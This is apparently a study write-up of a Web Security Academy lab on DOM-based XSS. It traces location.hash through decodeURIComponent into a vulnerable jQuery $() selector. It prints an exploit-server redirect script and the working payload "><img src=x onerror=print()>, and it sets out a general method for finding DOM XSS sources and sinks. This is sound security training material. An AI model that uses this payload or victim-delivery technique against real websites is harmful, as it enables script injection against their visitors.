## Lab Information

- **Type:** DOM-based XSS
    
- **Location:** Home page
    
- **Source:** `location.hash`
    
- **Sink:** jQuery `$()` selector
    
- **Event:** `hashchange`
    
- **Goal:** Deliver an exploit to the victim that executes `print()`
    

---

# 1. Lab Description

The home page contains a **DOM-based XSS vulnerability** in a jQuery selector.

The application reads the post title from:

```javascript
window.location.hash
```

and uses the value inside a jQuery `$()` selector.

The vulnerable code is:

```javascript
$(window).on('hashchange', function(){
    var post = $('section.blog-list h2:contains('
        + decodeURIComponent(window.location.hash.slice(1))
        + ')');

    if (post)
        post.get(0).scrollIntoView();
});
```

The important part is:

```javascript
$('section.blog-list h2:contains('
    + decodeURIComponent(window.location.hash.slice(1))
    + ')');
```

The attacker controls the value coming from the URL fragment.

---

# 2. Identify the Source

The source is:

```javascript
window.location.hash
```

The application removes the `#`:

```javascript
window.location.hash.slice(1)
```

and then decodes the value:

```javascript
decodeURIComponent(...)
```

Therefore, the attacker controls:

```text
https://LAB-ID.web-security-academy.net/#USER_INPUT
```

---

# 3. Identify the Sink

The sink is:

```javascript
$()
```

The user-controlled value is inserted into the jQuery selector:

```javascript
$('section.blog-list h2:contains(' + USER_INPUT + ')');
```

This makes the selector itself attacker-controlled.

---

# 4. Source → Sink

The complete data flow is:

```text
URL fragment
    ↓
location.hash
    ↓
hash.slice(1)
    ↓
decodeURIComponent()
    ↓
jQuery $()
    ↓
jQuery selector
    ↓
DOM XSS
```

This is the key pattern to recognize in this lab.

---

# 5. Why `hashchange` Is Important

The vulnerable code is registered as:

```javascript
$(window).on('hashchange', function(){
    ...
});
```

This means the vulnerable function runs when the URL fragment changes.

The attack therefore needs to cause the victim's browser to navigate to a URL containing the malicious hash.

The Exploit Server is useful because the victim opens the exploit page and is redirected to the vulnerable application with the malicious fragment.

---

# 6. Exploit Server

The Exploit Server was used to redirect the victim to the vulnerable page.

The payload used was:

```html
<script>
window.location = 'https://YOUR-LAB-ID.web-security-academy.net/#"><img src=x onerror=print()>';
</script>
```

The important part is the fragment:

```text
#"><img src=x onerror=print()>
```

The browser may display the URL encoded as:

```text
https://YOUR-LAB-ID.web-security-academy.net/#%22%3E%3Cimg%20src=x%20onerror=print()%3E
```

This is normal URL encoding.

---

# 7. Why the Payload Executes

The payload contains:

```html
<img src=x onerror=print()>
```

The important components are:

```text
<img>
    ↓
src=x
    ↓
Image fails to load
    ↓
onerror
    ↓
print()
```

Therefore, when the injected HTML is interpreted, the `onerror` handler executes:

```javascript
print()
```

---

# 8. Why the Exploit URL Looks Encoded

The View Exploit URL appeared as:

```text
https://YOUR-LAB-ID.web-security-academy.net/#%22%3E%3Cimg%20src=x%20onerror=print()%3E
```

This corresponds to:

```text
#"><img src=x onerror=print()>
```

For example:

```text
%22 → "
%3C → <
%3E → >
%20 → space
```

The application performs:

```javascript
decodeURIComponent(window.location.hash.slice(1))
```

so the encoded characters are decoded before being used.

---

# 9. Why the First Attempt Failed

The first attempt was:

```html
<script>
window.location = 'https://LAB-ID/#"><img src=x onerror=print()>';
</script>
```

The important lesson is that the **URL shown by View Exploit being encoded does not itself mean the exploit failed**.

URL encoding is expected.

The important thing is what happens after:

```javascript
decodeURIComponent()
```

and how the resulting value is processed by the vulnerable jQuery selector.

---

# 10. Exploit Flow

```text
Exploit Server
      ↓
window.location
      ↓
Victim opens vulnerable application
      ↓
Malicious #fragment
      ↓
hashchange event
      ↓
location.hash
      ↓
decodeURIComponent()
      ↓
jQuery $() selector
      ↓
Injected HTML
      ↓
<img src=x>
      ↓
onerror
      ↓
print()
```

---

# 11. Important Concept: jQuery Selector Sinks

When reviewing JavaScript, pay attention to:

```javascript
$(userInput)
```

or:

```javascript
$(someString + userInput)
```

because older/vulnerable jQuery behavior can allow attacker-controlled strings to be interpreted as HTML.

Other jQuery functions worth investigating include:

```javascript
$()
.html()
.append()
.prepend()
.after()
.before()
```

The exact exploit depends on how the data reaches the sink.

---

# 12. Methodology for DOM XSS

When hunting DOM XSS:

### Step 1 — Find the Source

Look for:

```javascript
location.hash
location.search
location.href
document.URL
document.referrer
window.name
```

### Step 2 — Trace the Data

Determine:

```text
Source
  ↓
Transformation
  ↓
Sink
```

### Step 3 — Identify the Sink

Here:

```javascript
$()
```

### Step 4 — Identify the Context

Here the input becomes part of a jQuery selector:

```javascript
:contains(USER_INPUT)
```

### Step 5 — Build a Context-Specific Payload

The successful payload was:

```html
"><img src=x onerror=print()>
```

### Step 6 — Deliver to the Victim

Use the Exploit Server to navigate the victim to:

```text
LAB-ID/#PAYLOAD
```

---

# 13. Important Lesson About `location.hash`

Unlike query parameters:

```text
?search=value
```

the fragment is:

```text
#value
```

and is normally processed client-side.

Therefore, when you see:

```javascript
location.hash
```

you should immediately investigate for DOM XSS.

---

# 14. Lab Checklist

-  Identify DOM XSS
    
-  Identify `location.hash`
    
-  Identify `hashchange` event
    
-  Identify `decodeURIComponent()`
    
-  Identify jQuery `$()` sink
    
-  Understand selector injection
    
-  Create malicious hash
    
-  Use Exploit Server
    
-  Redirect victim to vulnerable page
    
-  Trigger `hashchange`
    
-  Execute `print()`
    
-  Solve the lab
    

---

# 15. Final Payload

The payload used in the exploit URL was:

```html
"><img src=x onerror=print()>
```

The vulnerable application receives it through:

```text
location.hash
```

and the exploit is delivered through the Exploit Server.

---

# 16. Core Pattern

Remember this pattern:

```text
SOURCE
location.hash
      ↓
TRANSFORMATION
decodeURIComponent()
      ↓
SINK
jQuery $()
      ↓
CONTEXT
Selector / HTML interpretation
      ↓
PAYLOAD
"><img src=x onerror=print()>
      ↓
EXECUTION
print()
```

## Key Takeaway

> **When attacker-controlled `location.hash` reaches a jQuery selector sink, investigate whether the value can escape the selector and be interpreted as HTML.**

The most important skill from this lab is not memorizing the payload.

It's recognizing:

```text
location.hash
      ↓
hashchange
      ↓
decodeURIComponent()
      ↓
$()
      ↓
DOM XSS
```

And because the lab requires a **victim delivery**, the final step is to host a redirect on the Exploit Server that sends the victim to the vulnerable page with the malicious hash.